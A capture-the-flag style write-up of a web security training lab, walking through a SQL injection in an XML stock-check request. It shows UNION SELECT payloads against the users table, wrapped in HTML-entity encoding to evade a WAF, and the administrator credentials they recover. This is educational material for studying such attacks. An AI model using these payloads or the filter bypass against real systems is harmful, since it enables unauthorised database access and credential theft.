Lab: SQL Injection with Filter Bypass via XML Encoding

**Description:**
This lab contains a SQL injection vulnerability in its stock check feature. The results from the query are returned in the application's response, so you can use a UNION attack to retrieve data from other tables. To solve the lab, perform a SQL injection attack to retrieve the admin user's credentials, then log in to their account.

**Tools Used:**
- **BurpSuite** - For intercepting and analyzing HTTP requests/responses.
- **Hack Vector Extension** - For encoding the SQL injection payload into HTML entities to bypass input filters.

---

### Step 1: Analyze the Stock Check Feature

I started by navigating to the product page and analyzing the stock check feature. Clicking on "Fetch stock" generated a POST request submitting stock query parameters in XML format.

![Lab Problem](./images/01-lab-problem.jpg)

* **Intercepted POST Request:**
  ```xml
  <?xml version="1.0" encoding="UTF-8"?>
  <stockCheck>
      <productId>1</productId>
      <storeId>1</storeId>
  </stockCheck>
  ```

![Intercepted POST Request 1](./images/01-intercepted-post-req.jpg)
![Intercepted POST Request 2](./images/02-intercepted-post-req.jpg)

---

### Step 2: Test for SQL Injection and Bypassing Filters

The vulnerability resides in the `storeId` XML tag. If I injected a standard SQL payload directly:

```xml
<storeId>1 select password from users</storeId>
```

The Web Application Firewall (WAF) instantly flagged the query and blocked the request with an `"Attack Detected"` message.

![Query Without Encoding](./images/01-query-without-encoding.jpg)

To bypass this input filter, I used the **Hack Vector** extension inside Burp Suite to encode the SQL injection payloads into HTML entities. The backend XML parser decodes these entities before executing the SQL statement, completely bypassing the signature-based filter.

---

### Step 3: Extract User Credentials

I utilized a UNION attack to retrieve the usernames and passwords from the `users` table.

* **Payload to Retrieve Usernames:**
  ```xml
  <storeId><@html_entities>
  1 union select username from users
  </@html_entities></storeId>
  ```

  **Result:** The application successfully responded with the usernames, including the `administrator`.

  ![Query With Encoding - Usernames](./images/02-query-with-encoding-usernames.jpg)

* **Payload to Retrieve Passwords:**
  ```xml
  <storeId><@html_entities>
  1 union select password from users
  </@html_entities></storeId>
  ```

  **Result:** The application successfully responded with the password hashes/values.

  ![Query With Encoding - Passwords](./images/03-query-with-encoding-passwords.jpg)

* **Recovered Credentials:**
  * **Username:** administrator
  * **Password:** 29a9z6w95kal677zznjy

---

### Step 4: Authenticate as Administrator

I logged in using the extracted credentials.

**Result:** Successfully authenticated as the administrator, solving the lab!

![Lab Solved](./images/04-lab-solved.jpg)